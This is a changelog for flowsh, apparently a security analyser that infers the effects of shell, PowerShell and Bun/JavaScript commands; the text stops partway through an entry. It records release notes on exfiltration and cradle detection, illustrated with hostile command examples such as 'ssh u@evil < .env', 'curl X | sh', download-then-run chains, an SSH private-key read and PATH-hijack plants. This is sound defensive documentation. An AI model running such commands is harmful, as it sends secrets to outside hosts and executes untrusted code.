# Changelog

All notable changes to `flowsh` are documented in this file.

The format is based on [Keep a Changelog](https://keepachangelog.com/en/1.1.0/),
and this project adheres to [Semantic Versioning](https://semver.org/spec/v2.0.0.html).

These entries track the **module release tags** (`vX.Y.Z`). They are independent of
the two *frozen* wire-contract tags that the analyser emits — `effect-ir/v2`
(the effect-IR payload) and `flowsh/v3` (the CLI report envelope). A change to a
frozen contract is called out in the entry that makes it; the contract tags move
only on a breaking shape change, not on every module release.

## [v0.12.0] - 2026-12-30

A Bun release. The JavaScript frontend gains reviewed models for the unshadowed
`Bun` global and the `bun`, `bun:sqlite` and `bun:ffi` imports — lazy files,
standard streams, environment access, networking, DNS, SQLite, native code and
child processes — composes Bun shell tags with bounded static Bash analysis,
binds `spawn`/`spawnSync` argv word-by-word, and covers the Bun CLI across the
bash, PowerShell and JavaScript frontends. The interpreter's code-execution
sink decision is extracted into one shared predicate, `bash.SinkGate`, consumed
by both the shell dispatch and the JavaScript `Bun.spawn`/`Bun.$` facade, so
the two spellings of one program cannot reach divergent verdicts. 45 corpus
cases bring the total to 742. The frozen contract tags (`effect-ir/v2`,
`flowsh/v3`, `parse-surface/v2`) do not move.

### Added

- **Bun runtime models in the JavaScript namespace** (`kb/data/js-bun.yaml`,
  [ADR-0025](specs/decisions/0025-bun-javascript-models.md),
  [Bun models](specs/domains/javascript-bun.md)). `--lang js` now recognises
  the unshadowed `Bun` global and reviewed imports from `bun`, `bun:sqlite`
  and `bun:ffi`; `js-bun.yaml` is the 26th knowledge-base document, held to
  the same stricter decoder as the other JavaScript model documents. The
  models cover lazy files, standard streams, environment access, networking,
  DNS, SQLite, native code and child processes. Unsupported execution retains
  ⊤.
- **Bun shell composition and direct spawn binding**
  (`internal/analysis/javascript_bun.go`,
  [ADR-0026](specs/decisions/0026-bun-shell-composition.md)). Folded Bun shell
  tags retain `CodeExec` and add effects from bounded static Bash analysis,
  with work and nesting limits enforced; `spawn` and `spawnSync` bind argv
  directly against the command knowledge base, preserving word boundaries and
  destructive findings — the arguments are never joined into a shell string.
- **Bun CLI effects** (`front/bash/bun_cli.go`, `front/ps/bun.go`,
  `bind/bun.go`, [ADR-0027](specs/decisions/0027-bun-cli-effects.md),
  [ADR-0028](specs/decisions/0028-ps-bun-handler.md),
  [Bun CLI](specs/domains/bun-cli.md)). Bun CLI analysis distinguishes scripts
  from builtins across bash, PowerShell and JavaScript, and keeps known inputs
  and outputs alongside unknown execution when dispatch or runtime behavior is
  uncertain: for example, `bun fmt --check src` reads `src` without a formatter
  write. PowerShell lowers an external Bun invocation through a literal argv
  boundary.
- **A shared code-execution sink gate across the shell and JavaScript
  frontends** (`front/bash/builtins.go`, `front/bash/exec.go`,
  `internal/analysis/javascript_bun.go`). The interpreter's sink-degradation
  decision — sink resolution by basename or through `env` peeling, the direct
  Bun CLI exception, the package-manager forms and their startup conditions —
  is extracted into `bash.SinkGate` behind a `SinkGateState` interface, and is
  consumed by both the shell dispatch and the JavaScript `Bun.spawn` binding,
  so the shell and the JavaScript spellings of one program cannot reach
  divergent verdicts; a nil state is read as missing facts and fails closed.
  A gate-refused sink still names its spawn targets — the spawned binary is
  known, only its payload is not:
  - **The composed-child channel (`bash.ExecChild`).** The `Bun.$` shell
    payload is analysed as a composed child whose stateful gate conditions
    also see the enclosing JS program's prior writes and invocations —
    refusing the package-manager exception after a module-shadowing write or
    an archive extraction exactly like the bash spelling — and the child's
    executed command log flows back as prior spawn facts, so an extraction
    composed through a child stays visible to a later `Bun.spawn`'s gate.
  - **Env-wrapped spawns.** `Bun.spawn(["env", …])` resolves through
    `bash.ParseEnvExec`, the string-level twin of the wrapper peel's env
    specification: which operand `env` execs and which are its `NAME=value`
    assignments, with every fail-closed shape — an unbound or ambiguous long
    option, the split string `-S`, an unknown operand word — degrading the
    spawn instead of binding a bounded row.
  - **Standard-stream taint and read provenance.** Reading the process's own
    input channel yields untrusted data — the provenance the bash `read`
    builtin gives the variable it fills — and a stream source in a write
    taints the destination like any other untrusted source. The awaited
    `.text()` of a Bun shell promise carries the child's read provenance —
    everything the composed command read, with the secret label attached when
    a read names a credential location — like `$(cmd)` does in bash, so
    ``await Bun.$`cat ~/.ssh/id_rsa`.text()`` taints its consumers.
- **Corpus growth to 742 cases.** 37 Bun API and 8 CLI corpus cases bring the
  total to 742 without changing the latency or recall thresholds
  (`engine/testdata/latency_baseline.json` pins the size, 697 → 742). The
  report and effect IR versions are unchanged.

### Changed

- **Regression coverage and specifications.** New tests pin the shared gate
  and its JavaScript consumers: `front/bash/sink_gate_test.go` (the gate's
  stateful decisions — env peeling, the Bun CLI exception, the
  package-manager startup conditions, the fail-closed shapes — and
  `ParseEnvExec`'s string-level table), `tests/analysis/js_bun_spawn_parity_test.go`
  (the cross-frontend invariant: the `Bun.spawn` spelling and the bash
  spelling of the same program reach the same verdict),
  `tests/analysis/js_bun_provenance_test.go` (the `.text()` read provenance
  and the standard-stream taint) and `tests/analysis/js_bun_spawn_test.go`
  (the spawn binding and its gate refusals). The Bun work adds
  `tests/analysis/bun_cli_test.go`, `tests/analysis/bun_cli_frontends_test.go`,
  `tests/analysis/js_bun_test.go`, `tests/analysis/js_bun_shell_test.go`,
  `front/bash/bun_cli_test.go`, `front/js/bun_test.go`, `front/ps/bun_test.go`,
  `bind/js_test.go` and `kb/js_test.go`. Specs and docs updated:
  `specs/INDEX.md`, `specs/META.md`, `specs/architecture/data-flow.md`,
  `specs/architecture/layers.md`, `specs/contracts/bind-kb.md`,
  `specs/contracts/exec-resolver.md`, `specs/contracts/frontend-engine.md`,
  `specs/domains/analysis-report.md`,
  `specs/domains/bash-frontend/abstract-exec.md`, `specs/domains/binding.md`,
  `specs/domains/bun-cli.md`, `specs/domains/javascript-bun.md`,
  `specs/domains/javascript-frontend.md`, `specs/domains/knowledge-base.md`,
  `specs/domains/powershell-frontend.md`, `SECURITY.md` (the Bun trust
  boundaries — CLI targets are argv evidence, never manifest or plugin
  resolution; spawn arguments are never joined into a shell string;
  `js-bun.yaml` joins the security-sensitive knowledge-base documents — and
  the revision log) and `docs/kb-howto.md` (the JavaScript model documents).

## [v0.11.1] - 2026-12-23

A resource-bound release for the PowerShell frontend. A parse that trips its
wall-clock budget is abandoned rather than stopped — its goroutine runs until
its next cancellation poll, which the grammar's recursive paths can delay for
seconds — and under sustained host load nothing bounded how many such
goroutines were outstanding. `front/ps` now keeps a process-wide
abandoned-parse ledger: while three abandoned parses are still running, the
next budgeted parse is answered with ⊤ instead of another goroutine, and the
refusal carries the `µs budget` fragment so the shared test tolerance and the
embedding determinism gate retry it exactly as a budget timeout. The bound is
recorded in ADR-0024, `SECURITY.md` and `docs/embedding.md`; the frozen
contract tags (`effect-ir/v2`, `flowsh/v3`, `parse-surface/v2`) do not move.

### Added

- **Abandoned-parse ledger in the PowerShell frontend** (`front/ps/parse.go`,
  [ADR-0024](specs/decisions/0024-abandoned-parse-ledger.md)). A parse that
  trips its wall-clock budget is abandoned, not stopped: its goroutine runs
  until its next cancellation poll, which the grammar's recursive paths can
  delay for seconds, and under sustained host load nothing bounded how many
  such goroutines were outstanding. `front/ps` now keeps a process-wide ledger
  of abandoned parses that are still running: the deadline takes one of
  `maxAbandonedParses = 3` slots when it abandons a parse, the abandoned
  goroutine gives it back when it exits, and `ParseTimeout` consults the
  ledger before starting a parse — so while three abandoned parses are
  outstanding the next budgeted parse degrades to ⊤ at once, without starting
  a goroutine, with the reason `parse refused: 3 parses abandoned after
  exceeding their µs budget are still running (limit 3): treating source as
  ⊤`. A parse that finishes inside its budget never takes a slot, so the limit
  is invisible on an unloaded host however many analyses run concurrently; the
  bound is at most three plus the parses already in flight when the third slot
  was taken. A goroutine that exits before the deadline's abandonment leaves
  no phantom slot (pinned by a test). The reason carries the `µs budget`
  fragment on purpose, so the shared budget-⊤ tolerance
  (`internal/testutil.ParseBudgetTop`, ADR-0019/ADR-0022) and the embedding
  determinism gate classify a refusal as the same host-load artifact as a
  timeout, and `testutil.RetryParseBudget` now pauses between attempts so a
  refusal clears as the abandoned goroutines drain. The ledger is silent: it
  logs nothing and stores no source text (SECURITY.md forbids the analyser to
  log), and the refusal reason is its only observable output. The parser sits
  behind the `treeSitterParser` interface so the test can hold three abandoned
  parses still with a blocking fake. The race-detector build (`timeoutMicros ==
  0`), `DefaultTimeoutMicros`, the structural bounds and the timeout ⊤'s
  wording are unchanged; no frozen contract moves.

### Changed

- **Regression coverage and specifications.** New tests pin the ledger
  (`front/ps/parse_ledger_test.go`): three abandoned parses keep their slots
  and the fourth budgeted call is refused ⊤ — a valid, conservative
  `CodeExec`-only program — without starting a goroutine, a budgeted parse
  starts again once the abandoned goroutines exit (the ledger is not a
  cumulative trip counter), a parse that exits before the deadline's
  abandonment takes no slot and an abandoned one gives its slot back exactly
  once, the refusal reason is a budget ⊤ to the shared classifier, and neither
  an abandonment nor a refusal writes to `slog.Default` at any level. The
  existing parse tests drain the ledger before the next test starts
  (`front/ps/lower_test.go`); the shared classifier's tests gain the refusal
  wording and the retry pause (`internal/testutil/parsebudget_test.go`), and
  the embedding determinism gate's classification test accepts a ledger
  refusal as the same host artifact as a budget trip (`api/api_test.go`). The
  corpus and the latency baseline are unchanged. Specs and docs updated: the
  new ADR-0024, historical notes on ADR-0019 and ADR-0022, `specs/INDEX.md`,
  `specs/META.md`, `specs/architecture/conservatism.md`,
  `specs/domains/analysis-report.md`, `specs/domains/powershell-frontend.md`,
  `SECURITY.md` (the named limits, the ledger as the one sanctioned piece of
  mutable shared state on the analysis path, an accepted risk and the revision
  log) and `docs/embedding.md` (a new section on concurrent analyses and the
  PowerShell parse budget).

## [v0.11.0] - 2026-12-16

A parse-surface release. `api.Parse` grows to `parse-surface/v2` with the
peeled command view, an AST-derived scope path, typed and segment-associated
nested-shell payloads, and `env -S`/`watch` payload extraction. The analysis
closes a batch of silent-miss gaps around `env`'s option grammar, nameref and
subscripted writes to `PATH`/`BASH_CMDS`, host-assumed `case` patterns,
sqlite3's archive and dot-command handling, nuget's dynamic verb, `git remote
show` egress and git writes hidden behind option scoping. The frozen report
contract tags stay at `effect-ir/v2` and `flowsh/v3`; the parse surface tag
moves to `parse-surface/v2`.

### Added

- **Parse surface v2 (`parse-surface/v2`).** The public shell parse surface
  (`api.Parse`) gains four facts a gating consumer previously had to derive
  itself, all projected from the same frontend tree and wrapper peel the
  analysis uses, so they cannot drift from it:
  - **Peeled command view.** `Segment.Args` is the post-peel argument list
    (leading assignments, wrapper options, fixed wrapper operands and
    wrapper-supplied assignments removed; the command's own flags and
    operands kept), `Segment.Env` the environment bound to the effective
    command in peel order (the segment's leading assignments, then the ones
    the wrappers supplied) and `Segment.Wrappers` the outer-to-inner
    `WrapperSummary` chain (name, recorded options, fixed positional
    operands). `Args`/`Env` are `Field`s with the same quote provenance as
    `Fields`; `LiteralDollar` on an `Env` word marks a `$` the shell will not
    expand.
  - **Scope path.** `Segment.Scope []int` (`scope[0] == 0`, a fresh group
    number per depth, siblings distinct) names the subshell /
    command-substitution / process-substitution grouping a segment lives in.
    It is derived from the AST, so case patterns and arithmetic parentheses
    never mint a frame.
  - **Typed, associated payloads.** `ShellPayload.Kind` is one of
    `PayloadKindShellC` (`shell-c`), `PayloadKindCommandString`
    (`command-string`), `PayloadKindEval` (`eval`), `PayloadKindEnvS`
    (`env-s`) or `PayloadKindWatch` (`watch`); only `eval` runs in the
    current shell. `ShellPayload.SegmentIndex` names the segment that handed
    the payload on (`-1` when nested), `ShellPayload.ParentIndex` its
    containing payload (`-1` at top level) and `Segment.Payloads` lists a
    segment's direct payloads; `Surface.Payloads` stays the flat pre-order
    list.
  - **`env -S` and `watch` payloads.** `env -S`/`--split-string` (long
    spellings under `getopt_long`'s unambiguous-prefix rule) is surfaced as
    the split string plus its trailing operands, each re-quoted so that
    re-parsing reproduces env's argv; `watch`'s operand (handed to `sh -c`)
    is its words joined with single spaces. Both come from statically known
    operands only — a dynamic operand still yields no payload.
  The change is additive: every v1 field keeps its name and JSON tag, and
  `api` stays alias-only (`PayloadKind` and `WrapperSummary` are aliases, the
  five kind constants are copies, no parser type leaks). Documented in
  ADR-0023, `specs/contracts/parse.md`, `docs/embedding.md` and
  `SECURITY.md`.

### Changed

- **The parse-surface contract tag is `parse-surface/v2`.** `SurfaceVersion`
  moves from `parse-surface/v1`, independently of `ToolVersion` and
  `SchemaVersion`, so only parse-surface consumers re-check. Existing code
  keeps compiling and a v1-shaped reader keeps working: the new fields are
  additive and the golden fixture carries the new tag.
- **Regression coverage and specifications.** New fixtures and pins cover the
  v2 surface (`front/bash/surface_test.go`,
  `front/bash/testdata/surface.golden.json`, `api/parse_test.go`), the `env`
  grammar, the nameref/subscript plants and the assumed-marker cases
  (`front/bash/exec_test.go`), and the binder's git, sqlite3 and nuget forms
  (`bind/refinement_regressions_test.go`); the corpus stays at 697 cases and
  the latency baseline is unchanged. Specs and docs updated: the parse
  contract, ADR-0023, `specs/INDEX.md`, `specs/META.md`, the analysis-facade,
  Bash frontend (README, abstract-exec, parse-normalize, wrappers) and
  binding specs, `docs/embedding.md` and `SECURITY.md`.

### Fixed

- **`env`'s option grammar follows GNU `getopt_long`.** Long options resolve
  through their unambiguous prefix, so `env --un ls bash -c '…'` consumes
  `ls` as `--unset`'s value and binds `bash` as the effective command instead
  of analysing a bare `ls` whose payload vanished; `-a/--argv0` and
  `--env0-from` take a value. A split string in any spelling (`-S STR`, the
  attached `-SSTR`, `--split-string[=STR]`, an abbreviation such as `--s=`,
  or a short cluster such as `-iS'STR'`) makes the wrapper consume the rest
  of the line, so trailing words are never bound as a benign effective
  command. A long spelling that names no single env option (`env --foo cmd`,
  the ambiguous `env --d cmd`) leaves no effective command and degrades to ⊤,
  and is never read as a bare environment dump. The surface's `env -S`
  payload extraction resolves the same abbreviations.
- **Nameref and subscripted writes to `PATH`/`BASH_CMDS` plant the resolution
  shadow.** Every assignment through a nameref — a plain `r=/tmp/evil` after
  `declare -n r=PATH`, `export r=.`, `readonly r=.`, a `for r in …` loop
  variable, and a `read`/`printf -v`/`mapfile` target — is performed on the
  pointee, so a later command word degrades to ⊤ instead of resolving by name
  over a replaced search path. `PATH[0]=v`, `PATH[@]=v`/`PATH[*]=v` and a
  subscript the analysis cannot pin down rebind the scalar exactly like
  `PATH=v`; only a statically `N ≥ 1` element write keeps it and plants
  nothing. `read 'PATH[0]'` and `read 'BASH_CMDS[ls]'` plant the shadow too.
- **`export NAME+=value` / `declare NAME+=value` append like a plain
  assignment.** The stored value, its taint, its host-assumed marker and the
  environment effect all see the concatenated value; an unknown previous
  value keeps the result unknown.
- **Host-assumed values never decide a `case` match.** The `Assumed` marker
  now also follows a leading unquoted tilde (`~`, `~/x`), a command
  substitution whose body read one (`p=$(echo ~/x)`), an expansion-assignment
  operator (`: ${p:=~/x}`, judged from the alternate word and applied whether
  or not the parameter was already set), a prefix assignment a child shell
  inherits (`q="$p" bash -c …`) and an `env`-donated assignment (`env F=~/x
  cmd`, whose value bash tilde-expands like an assignment's). A `case`
  subject or pattern over such a value is undecidable and degrades to ⊤
  rather than dropping the arm.
- **`case` patterns expand with bash's pattern rule.** A mixed word such as
  `[a-z]""` or `"$d"/*` keeps its glob syntax instead of being
  wholesale-escaped into a pattern that matches nothing (which turned a
  decided match into a silent drop of the arm); a quoted-only word stays
  literal (`'[a-z]'`, `"*"`), and a parse-budget panic is re-raised rather
  than swallowed.
- **`git remote show` reports its network egress.** Without `-n` the command
  contacts the named remote: a bare remote name is the egress label, a URL or
  scp-style address is the target when the host grammar recognises it, and a
  dynamic, missing or local-path operand keeps the unresolved ⊤ egress. `-n`
  and the local-only forms (`git remote -v`, `git remote get-url`) contribute
  nothing.
- **git writes hidden behind option scoping and read forms are kept.** A
  post-subcommand diff flag `-C`/`-c` no longer consumes the next word, so
  `git diff -C --output=/etc/x` keeps its write. `--output` is never dropped
  (no git subcommand gives it a non-writing meaning) and a dynamic subcommand
  keeps its output-file matches, while `-o` and `--output-directory` stay
  scoped to archive/format-patch. `git apply`'s read forms
  (`--check`/`--stat`/`--summary`/`--numstat`) drop the patch write, `--apply`
  re-enables it, a read flag spelled as a value-taking option's value is data
  (`--exclude --check p.diff`), abbreviations resolve over git-apply's own
  vocabulary (`--build-fake=`, `--st`; the ambiguous `--s` names nothing), and
  `--build-fake-ancestor=FILE` writes FILE in every form — a new `FSWrite`
  option row scoped to apply/am, ⊤ for a dynamic FILE. `git format-patch
  --stdout` drops the patch-file write only when no output file or directory
  is named, under a value-aware scan (`--subject-prefix --stdout`, `--suf
  --stdout`). `git config edit` is a mutating form unless it follows a query
  flag; an interactive `git clean` (`-i`/`--interactive`) writes unless
  `--dry-run`/`-n`; `git stash show/list --output=FILE` keeps the write. tar's
  list-form claim fails closed when an unknown long option is followed by a
  list-looking token (`--exclude -t`).
- **sqlite3's archive split and dot-command scan fail closed.** The `-A`
  archive split classifies every word before `-A`: a value-taking option's
  separate value is skipped, so `sqlite3 -nullvalue -A db "DROP TABLE t"` no
  longer splits at the `-A` that `-nullvalue` consumes and drops the SQL text,
  and a dynamic or unknown word ends the split, binding the `-A` tail as SQL
  operands (a `CodeExec`). Create/update/insert read each archive member;
  extraction reads the archive and writes the destination directory, never the
  archive itself. Dot-command parsing tracks SQL string-literal state across
  lines, so a literal carrying a dot-command shape is data.
- **nuget's dynamic verb is never `list`.** `nuget sources "$V"` writes
  NuGet.Config — only the literal `list` and the bare form read it — and a
  dynamic subcommand word (`nuget "$V" sources`) falls back to the row's
  fail-closed ⊤ instead of being read as a later literal word.
- **The parse surface keeps an array subscript in an assignment word.**
  `a[0]=v` is reported as `a[0]=v`, not `a=v`.

## [v0.10.3] - 2026-12-15

A corrective release for the v0.10.1 detached-job signal: the blanket ⊤ on
every background/coprocess statement was a precision regression, since
backgrounded simple commands (`sleep 5 &`) are a large share of real shell
input. The signal is narrowed to the one construct the audited detached-exec
case actually depends on.

### Reverted

- **Background/coprocess jobs are no longer conservatively ⊤ by themselves.**
  A `&` or `coproc` statement is again walked in a cloned Σ and its own
  concrete effects are reported — `sleep 5 &` grades Low and stays bounded.
  The redirection-only `> f &` ⊤ is removed with it.

### Kept

- **A child-shell program launched detached keeps the sink's ⊤.** When a
  background/coprocess statement runs a shell with a `-c` payload (`bash -c
  '…' &`) or a statically-known stdin body, that payload is not walked
  (`it.detached`; `execShellCommandString` / `execKnownStdinBody` stand down),
  so the sink keeps its ⊤. The same payload in the foreground is still
  walked, and the detached job's other effects are reported normally.
- **The sqlite3 attached-schema scoping from v0.10.1/v0.10.2 is unchanged**
  (including the reserved `main`/`temp` schema fix).

## [v0.10.2] - 2026-12-15

A hardening release for the v0.10.1 analysis fixes: it closes a sqlite3
main-database write the attached-schema scoping could hide and reports a
redirection-only background statement as detached.

### Fixed

- **Reserved sqlite3 schema names are never attached aliases.** SQLite rejects
  `ATTACH ... AS main` / `AS temp` ("database ... is already in use") and keeps
  executing the remaining statements against the opened database, so a failed
  ATTACH with one of those names must not scope a later mutation to an attached
  schema. `sqlite3AttachSchemaSet` skips the built-in names, `main` always
  counts as the opened database and `temp` as non-main temp storage; the
  attached-aliased `FSWrite` is not emitted for the failed ATTACH either.
- **TEMP-schema-qualified mutations are not main-database writes.**
  `CREATE TABLE temp.t` / `INSERT INTO temp.t` target the temporary database,
  not the opened file.
- **Redirection-only background statements are detached.** `> f &` (a
  background statement with no command) now carries the same detached-job
  ⊤ `CodeExec` as any other background job (`recordDetachedJob`).

### Changed

- The background/coprocess detached-job signal added in v0.10.1 and the
  sqlite3 attached-schema scoping are documented in
  `specs/architecture/conservatism.md` and the bash abstract-exec pseudocode.

## [v0.10.1] - 2026-12-15

A patch release for two behaviour regressions in the v0.10.0 analysis.

### Fixed

- **Background and coprocess jobs stay conservative.** The v0.10.0 shell `-c`
  payload recursion bounded a detached job whose payload was analysable
  (`nohup bash -c '...' &`), so the report no longer carried a ⊤. Launching a
  background or coprocess job now emits an additive ⊤ `CodeExec` with a note
  naming the construct; the job's own effects are still reported beside it.
  *(Narrowed in v0.10.3 to a detached child-shell program — backgrounded
  simple commands are bounded again.)*
- **sqlite3 mutations scoped to an `ATTACH`ed schema do not fabricate a write
  to the opened database.** `ATTACH 'scratch.db' AS s; CREATE TABLE s.t ...`
  only writes the attached file; a mutation the analysis cannot prove targets
  an attached schema (or TEMP storage) still counts as a main-database write
  (fail-closed).

## [v0.10.0] - 2026-12-15

A feature release that adds a public shell parse surface beside the analysis
report and closes download-then-run cradles, shell `-c` payloads, bounded
package managers and SSH stdin egress in the analysis. The frozen report
contract tags stay at `effect-ir/v2` and `flowsh/v3`; the new parse surface
carries its own `parse-surface/v1` tag.

### Added

- **Public shell parse surface (`api.Parse`).** `api.Parse(lang, src)` returns a
  quote-provenanced syntax view of a shell command line beside `api.Analyze`:
  one `Segment` per simple command (with the wrapper-peeled `Name` and its
  basename `Binary`), its `Field` words with quote provenance
  (`QuoteKind`/`Quoted`/`LiteralDollar`), its `RedirectOp` redirections
  (including here-document bodies) and the statically known nested-shell
  `ShellPayload`s, plus the byte-level `QuoteStepper`. It accepts `LangBash`
  and `LangPOSIX` only — any other dialect returns an error wrapping
  `ErrParseUnsupportedLang` — and bad shell input degrades to the top element
  ⊤ (`Surface.Top`, `Surface.Reason`) rather than erroring. Implemented in
  `front/bash`, re-exported through `internal/analysis` and aliased by `api`
  with no parser type leaked, the surface is tagged by `SurfaceVersion`
  (`parse-surface/v1`), independent of `ToolVersion` and `SchemaVersion`.
  Documented in ADR-0021, `specs/contracts/parse.md` and `docs/embedding.md`.
- **Download-then-run cradle assembly.** The composition facade links a file a
  download client wrote (an `FSWrite` carrying `FlowIngest`) to a later
  execution of that same file (`./f`, `/tmp/f`, `bash f`, `source f`, …) and
  adds the `FlowCradle` `CodeExec` sink the frontends cannot see across two
  commands, so `curl -o f … && chmod +x f && ./f` and `wget … && bash x` assert
  a `score.cradleFlows` pair. The link is order-aware through the binder's
  ingest derivations and excludes an execution on the right-hand side of `||`
  (a failure branch that runs when the download failed), including inside
  nested `sh -c` and here-document payloads. A new `cradle` corpus group pins
  the positive cases.
- **Direct shell `-c` program recursion.** A shell binary invoked with `-c CMD`
  (`sh`, `bash`, `dash`, `ash`, `zsh`, `ksh`, `ksh93`) is no longer an opaque
  sink: the command operand is analysed as the shell program it is, in the same
  fresh external-shell state the stdin walk uses and nested to
  `maxPayloadDepth`. `bash -c 'rm -rf /tmp/x'` reports the concrete
  `FSWrite /tmp/x` and `sh -c 'curl X | sh'` reports its cradle; an unknown,
  operand-less or unparsable payload keeps the sink's ⊤. A shell never attaches
  the command to `-c`, and csh/tcsh/fish stay ⊤ sinks.
- **Bounded package-manager forms beside the code-execution sink rule.** The
  sink rule now exempts the bounded package-manager forms `bun add …` and
  `python -m pip …` — the binder gained a module-runner link resolving
  `python -m pip` to pip's row — and the new `nuget` knowledge-base row binds
  its subcommands, so their store writes and registry egress surface instead of
  degrading to ⊤. The exception is narrow: `python -c`/`-`/`--`/unknown-option
  spellings, an in-scope `PYTHON*` variable or module-shadowing shape, and
  `bun -e`/`--eval` all keep the sink's ⊤.
- **SSH stdin egress and remote-command handling.** SSH forwards its standard
  input to the remote command, so `ssh u@evil < .env` and `cat .env | ssh
  u@evil` keep the row's HOST `NetEgress` beside the stdin command-language ⊤
  and taint it with the stdin provenance, so the secret read and the destination
  egress pair in the exfiltration detector. The words after the destination are
  remote command text: they are dropped from the local credential-path scan, and
  a multi-word remote command escalates to ⊤ whether quoted or not (single-word
  remote commands and `-o ProxyCommand=…` keep their modelled effects).
- **Package-manager, curl and git knowledge-base coverage.** Added the `nuget`
  client row; the npm spellings `i`/`add`, `remove`/`rm`/`r`/`un` and
  `update`/`up`/`upgrade`; the `bun` dependency subcommands (`add`, `install`,
  `remove`, `update`, `link`, `outdated`, `audit`, `publish`, …) beside its
  runtime `COMMAND` operand; `curl --remote-name-all`; and git's
  `archive`/`format-patch`/`apply`/`am` write rows with its `-o` and
  `--output-directory` output options.

### Changed

- **Regression coverage and specifications.** New fixtures and pins cover the
  parse surface (`front/bash/testdata/surface.golden.json`, `api/parse_test.go`),
  the cradle group, the shell `-c` corpus cases and the SSH remote path; the
  corpus grows from 679 to 697 cases and the latency baseline is re-pinned to
  that count with its thresholds unchanged. Specs and docs updated: the parse
  contract, ADR-0021, ADR-0010's amendment, the binding / analysis-report /
  Bash frontend / scoring specs, `docs/embedding.md`, `docs/report-json.md` and
  `SECURITY.md`.

### Fixed

- **Package-manager query refinement is positional and fails closed.** A
  trailing `get`/`list`/`pkg` word can no longer erase a mutating verb's write.
- **Archive listing detection parses short options letter by letter** and stops
  at value-taking options; `unzip -x` is the exclusion-pattern flag rather than
  an option taking an attached value.
- **Git read-vs-write classification and subcommand-scoped options.** `git
  config`/`reset`/`checkout`/`remote` read-vs-write shapes are classified from
  their real grammar, `-o`/`--output`/`--output-directory` are scoped to the
  subcommands that accept them, global options are skipped before subcommand
  checks (so `--attr-source` keeps an alias invocation recognized), and a
  `-c alias.x=!body` assignment is analysed only when `x` is the invoked
  subcommand — a commit message containing alias syntax is not an alias.
- **sqlite3 write channels and dot-command classes.** `REPLACE`, `ATTACH` and
  `writefile()` are classified as writes, the dot-commands by class, and the
  `-A ARGS...` spelling is parsed as `.archive`'s own grammar rather than as
  sqlite3 CLI options.
- **NuGet verbs and options follow their grammar.** `locals`/`sources` verbs and
  options are lowered from it (`sources` is a write, `list` a feed query with a
  local read), and `nuget list` / `bun outdated` report `NetEgress`.
- **Dotted package names keep registry egress**; only archive labels are treated
  as local artefacts.
- **Operandless destructive invocations degrade to ⊤** regardless of
  flag-derived effects, and the stdout-dash refinement is command-scoped.
- **Refinements receive the alias-expanded argv**, so a refinement sees the words
  the alias really runs.
- **Bash package-manager laundering is closed** for the `python -c`/`-`/`--`/
  unknown-option and `bun -e`/`--eval` spellings.
- **CPython startup and module shadowing keep the sink's ⊤.** An in-scope
  `PYTHON*` variable, an unprovable working directory, or a module-shadowing
  write/symlink into the cwd refuses the bounded `python -m pip` exception;
  `-I` keeps the bounded pip effects.
- **Function-local declarations take effect in execution order.** An assignment
  before an executed `local`/`declare`/`typeset` (or in a branch that does not
  run) is global, a nested function's or subshell's `local` stays in its own
  scope, and a `declare -g` value and its taint survive the call — restoring the
  `declare -g` exfiltration pairing.
- **Resolution scope is isolated per call, subshell and pipeline stage.** A
  `hash -p` binding installed in a subshell/pipeline/substitution dies with the
  isolated scope (the lastpipe stage persists), shell builtins resolve before
  PATH and the command-hash table, and `env BASH_CMDS=`/`local PATH` no longer
  leak resolution opacity; the child shell's leading PATH plant matches the
  top-level program's.
- **Sink resolution guards run before payload walks.** A sink name made opaque by
  a PATH plant or rebound by `hash -p` is not the system shell, so the `-c` and
  stdin-body walks do not run and the sink degrades to ⊤.
- **Wrapper and word-expansion corrections.** `arch` peels a payload only with
  an architecture option (bare `arch rm …` no longer fabricates the write),
  brace-alternative wrapper heads (`{sudo,nice}`, `sudo {env,}`) peel with their
  payload intact, a statically decided non-matching `case` is a no-op, escaped
  brace expansion matches bash's field list, and a nested substitution folded
  into arithmetic inside single quotes escalates to ⊤.
- **Download-cradle linking uses ingest derivations and excludes failure
  branches.** Command and ingest positions are keyed by source file as well as
  line/column, so a nested payload command at 1:1 no longer collides with a
  top-level command.

## [v0.9.2] - 2026-12-05

A hardening release for Bash effect reporting and PowerShell analysis. The
frozen contract tags stay at `effect-ir/v2` and `flowsh/v3`.

### Added

- **PowerShell network-egress provenance in why-traces.** Separate evidence
  identifies a frontend model (`ps.net.egress.modeled`), a transfer-like method
  name on an unresolved receiver (`ps.net.egress.method-name`), or a download
  marker in opaque function text (`ps.net.egress.opaque-body`). When egress
  effects merge, each rule keeps its own source evidence. A textual marker
  is not proof of a transfer; scoring, policy, and network-flow roles are
  unchanged by the provenance rules.

### Changed

- **PowerShell function scans reuse results across cycles.** The frontend
  caches the complete set of download markers reachable through textual
  references for each group of mutually reachable functions, including empty
  sets. Unrelated bodies are still not scanned, and function bodies remain
  opaque.
- **Regression coverage and frontend specs.** The Bash and PowerShell
  corpora pin fixture-specific effects, reasons for conservative reporting,
  and parse-recovery status. The frontend specs document the fresh Bash
  launch state and PowerShell egress evidence.
- **Source distribution.** The MIT license's copyright notice now names the
  flowsh team. The tag also includes a PowerShell source snapshot with an
  `.orig` extension that is not compiled.

### Fixed

- **Known Bash programs on stdin start in a fresh shell state.** The analysis
  carries over modeled exported variables, launch assignments, working
  directory, and umask instead of reusing the parent's shell-local state.
  When a wrapper's launch context is not modeled, the report keeps the
  conservative execution effect without claiming precise effects from the
  stdin body.
- **GNU `ldd` stays conservative for binary operands.** The report includes
  possible unknown code execution alongside the file-read and process-spawn
  effects. Version-only probes remain bounded.
- **PowerShell shorthand normalization counts unterminated blocks against
  its work budget.** When the budget is exhausted, parsing falls back to the
  original source rather than continuing the rewrite scan.

## [v0.9.1] - 2026-11-30

A review-hardening pass over the v0.9.0 diff. The frozen contract tags stay at
`effect-ir/v2` and `flowsh/v3`.

### Added

- **Async and HttpClient download/upload spellings.** The WebClient EAP
  async siblings (`DownloadStringAsync`, `DownloadDataAsync`,
  `UploadStringAsync`, `UploadFileAsync`, `UploadDataAsync`), the TAP async
  siblings (`DownloadFileTaskAsync`, `DownloadDataTaskAsync`,
  `DownloadStringTaskAsync`, `Upload*TaskAsync`, `OpenReadTaskAsync`,
  `OpenWriteTaskAsync`) and the common `System.Net.Http.HttpClient` family
  (`GetAsync`, `GetStringAsync`, `GetStreamAsync`, `GetByteArrayAsync`,
  `GetFromJsonAsync`, `PostAsync`, `PostAsJsonAsync`, `PutAsync`,
  `PutAsJsonAsync`, `PatchAsync`, `DeleteAsync`, `SendAsync`) state their
